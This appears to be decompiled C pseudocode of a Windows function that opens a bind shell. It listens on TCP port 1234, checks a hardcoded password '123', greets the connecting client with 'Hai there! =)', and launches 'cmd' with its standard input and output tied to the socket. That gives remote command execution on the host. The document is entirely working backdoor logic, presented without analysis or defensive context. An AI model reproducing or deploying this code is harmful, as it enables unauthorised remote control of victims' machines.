extern char g_eb8e2f;
extern char g_eb8e85;
extern char g_eb8ea1;
extern char g_eb8eb3;
extern char g_eb8ebf;

void VM_1()
{
    int tmp_1192;  // tmp #1192
    int tmp_697;  // tmp #697
    unsigned int *v1;  // [bp-0x300], Other Possible Types: void*
    char v4;  // [bp-0x274]
    unsigned int *v6;  // eax
    void* v8;  // ebx
    unsigned int *v9;  // eax
    unsigned int *v10;  // esi
    unsigned int v11;  // ebp
    unsigned int v12;  // eax

    WSAStartup(514, &v4);
    v6 = WSASocketA(2, 1, 6, NULL, 0, 0);
    tmp_1192 = *((int *)(8 + g_eb8e85));
    *((short *)(*((int *)(8 + g_eb8e85)) - 224)) = 2;
    htons(1234);
    *((short *)(tmp_1192 - 222)) = *((int *)g_eb8ebf);
    htonl(0);
    *((int *)(g_eb8ea1 + -220)) = g_eb8e2f;
    v8 = 0;
    bind(v6, g_eb8ea1 - 224, 16);
    v1 = v6;
    listen(v1, 1);
    v9 = accept(v1, *((int *)(8 + g_eb8e85)) - 224, v8);
    v10 = v9;
    v11 = *((int *)(8 + g_eb8e85));
    memset(*((int *)(8 + g_eb8e85)) - 208, v8, 0xc8);
    recv(v10, v11 - 208, 200, v8);
    v12 = strcmp(v11 - 208, "123");
    v1 = v8;
    g_eb8eb3 = v10;
    g_eb8ea1 = v11;
    if (!v12)
    {
        send(g_eb8eb3, "Hai there! =)", 13, v1);
        tmp_697 = *((int *)(12 + g_eb8e85));
        *((int *)(g_eb8ea1 + -696)) = 68;
        *((short *)(g_eb8ea1 - 648)) = 0;
        *((int *)(g_eb8ea1 - 632)) = 2;
        *((int *)(g_eb8ea1 - 636)) = 2;
        *((int *)(g_eb8ea1 - 640)) = 2;
        *((int *)(g_eb8ea1 - 652)) = 257;
        *((int *)(g_eb8ea1 - 684)) = tmp_697;
        *((int *)(g_eb8ea1 - 688)) = tmp_697;
        *((int *)(g_eb8ea1 - 644)) = tmp_697;
        CreateProcessA(tmp_697, "cmd", tmp_697, tmp_697, 1, tmp_697, tmp_697, tmp_697, g_eb8ea1 - 696, g_eb8ea1 - 712);
    }
    else
    {
        send(g_eb8eb3, "Invalid Password", 16, v1);
        closesocket(*((int *)g_eb8ebf));
    }
    return;
}
